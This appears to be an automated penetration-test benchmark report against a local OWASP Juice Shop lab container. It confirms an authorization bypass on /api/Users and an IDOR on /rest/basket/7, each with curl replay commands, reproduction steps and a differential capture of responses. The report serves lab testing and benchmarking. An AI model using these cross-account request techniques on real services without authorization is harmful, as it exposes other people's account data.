# Juice Shop demo — confirmed IDOR proof

Deterministic end-to-end run of `docker compose up --build --abort-on-container-exit`
(mock planner, no API key). The report below is the Markdown export written by
`harness benchmark --benchmark benchmarks/juice-shop.yaml`; the differential
capture after it is a replay of the same confirmed case against the lab image.

- Image: `bkimminich/juice-shop:v17.1.1`
- Planner: mock (deterministic) | adapters: nuclei | max concurrency: 1
- Generated: 2026-12-05T22:18:13Z
- Result: 3 candidates, 2 confirmed, 1 discarded (33% candidate rejection rate; 0% confirmed false positives)

## Full report

# Security assessment — juice-shop-local

- Generated: 2026-12-05T22:18:13.249473545+00:00
- Scope: http://127.0.0.1:3000
- Planner: mock (deterministic) | adapters: nuclei | max concurrency: 1
- Skills: ~/.feral/skills + ./.feral/skills (progressive)
- Budgets: tokens 250000 | tool invocations 5

## Summary

| metric | value |
|---|---|
| attempts | 3 |
| candidates awaiting replay | 0 |
| confirmed findings | 2 |
| discarded candidates | 1 |
| attack chains | 0 |
| wall clock | 0m39s |
| tool time | 0.0 s |
| tool-minutes per confirmed finding | 0.0 |
| tokens | 0 |
| tokens per confirmed finding | 0.0 |
| candidate rejection rate | 33% |

## Confirmed findings

### High

#### auth_bypass — `http://127.0.0.1:3000/api/Users`

- Severity: **High** — an authentication or authorization boundary is crossed
- Technique: benchmark seed: known lab case /api/Users
- Proof: `auth_bypass`
- Evidence: vertical privilege bypass: GET /api/Users returned HTTP 200 to user_a and exposed identifiers belonging to user_b ($.data[21].email, $.data[21].id, $.data[6].id); the same request without a session returned HTTP 401
- Reproduce with:

```bash
curl -i -sS -X GET 'http://127.0.0.1:32792/api/Users' -H 'Authorization: $AUTHORIZATION'
```

- Reproduce:
  1. Start a fresh isolated target container
  1. Authenticate user_a via the configured login flow
  1. GET /api/Users with no session -> HTTP 401
  1. GET /api/Users with user_a -> HTTP 200 exposing user_b ($.data[21].email, $.data[21].id, $.data[6].id)
  1. Replay: curl -i -sS -X GET 'http://127.0.0.1:32792/api/Users' -H 'Authorization: $AUTHORIZATION'
  1. Candidate technique from the ledger: benchmark seed: known lab case /api/Users

#### idor — `http://127.0.0.1:3000/rest/basket/7`

- Severity: **High** — one account can read another account's data
- Technique: benchmark seed: known lab case /rest/basket/7
- Proof: `data_leak`
- Evidence: cross-account read: GET /rest/basket/7 as user_a returned HTTP 200 and exposed user_b's identifiers ($.data.UserId); anonymous request -> HTTP 401; owner user_b sees the same object (HTTP 200); own-object control /rest/basket/6 -> HTTP 200; missing-object control: /rest/basket/100007 -> HTTP 200; cross-account parity: response matches user_b's own-object view (and differs from user_a's own object)
- Reproduce with:

```bash
curl -i -sS -X GET 'http://127.0.0.1:32791/rest/basket/7' -H 'Authorization: $AUTHORIZATION'
```

- Reproduce:
  1. Start a fresh isolated target container
  1. Authenticate roles user_a and user_b via the configured login flows
  1. GET /rest/basket/7 with user_a -> HTTP 200 (anonymous control HTTP 401)
  1. GET /rest/basket/7 with user_b (owner control) -> HTTP 200
  1. GET /rest/basket/6 with user_a (own-object control) -> HTTP 200
  1. Missing-object control /rest/basket/100007 -> HTTP 200
  1. Replay: curl -i -sS -X GET 'http://127.0.0.1:32791/rest/basket/7' -H 'Authorization: $AUTHORIZATION'
  1. Candidate technique from the ledger: benchmark seed: known lab case /rest/basket/7

## Discarded candidates

- `http://127.0.0.1:3000/api/Products/1` (idor, benchmark seed: known lab case /api/Products/1): no authentication boundary: GET /api/Products/1 answered HTTP 200 without a session

## Attempts

| target | class | technique | result | tokens |
|---|---|---|---|---|
| http://127.0.0.1:3000/rest/basket/7 | idor | benchmark seed: known lab case /rest/basket/7 | confirmed | 0 |
| http://127.0.0.1:3000/api/Users | auth_bypass | benchmark seed: known lab case /api/Users | confirmed | 0 |
| http://127.0.0.1:3000/api/Products/1 | idor | benchmark seed: known lab case /api/Products/1 | discarded | 0 |

## Differential capture for the confirmed IDOR

Two throwaway accounts were created on the lab image and replayed against
`/rest/basket/7`; `user_a` owns basket 6 and `user_b` owns basket 7.

| request | role | HTTP status | body |
|---|---|---|---|
| `GET /rest/basket/7` | anonymous | **401** | login required |
| `GET /rest/basket/7` | `user_a` (attacker) | **200** | `user_b`'s basket, `$.data.UserId = 23` |
| `GET /rest/basket/7` | `user_b` (owner) | **200** | identical document |
| `GET /rest/basket/6` | `user_a` (own-object control) | **200** | `user_a`'s basket, `$.data.UserId = 22` |
| `GET /rest/basket/100007` | `user_a` (missing-object control) | **200** | `{"status":"success","data":null}` |

`user_a` reading `user_b`'s basket returns the same document the owner sees
(empty structural diff), while the own-object control differs in exactly the
ownership fields:

```diff
--- GET /rest/basket/7 as user_a
+++ GET /rest/basket/6 as user_a
@@
-  "UserId": 23,
+  "UserId": 22,
@@
-  "id": 7,
+  "id": 6,
@@
-  "createdAt": "2026-12-05T21:27:04.220Z",
+  "createdAt": "2026-12-05T21:27:04.188Z",
```

Raw body of the cross-account read (`user_a` -> basket 7):

```json
{"status":"success","data":{"id":7,"coupon":null,"UserId":23,"createdAt":"2026-12-05T21:27:04.220Z","updatedAt":"2026-12-05T21:27:04.220Z","Products":[]}}
```

The anonymous control returning `401` while both authenticated roles receive
the same document is the boundary the verifier requires: the endpoint is not
public, and the response carries the other account's identifier.
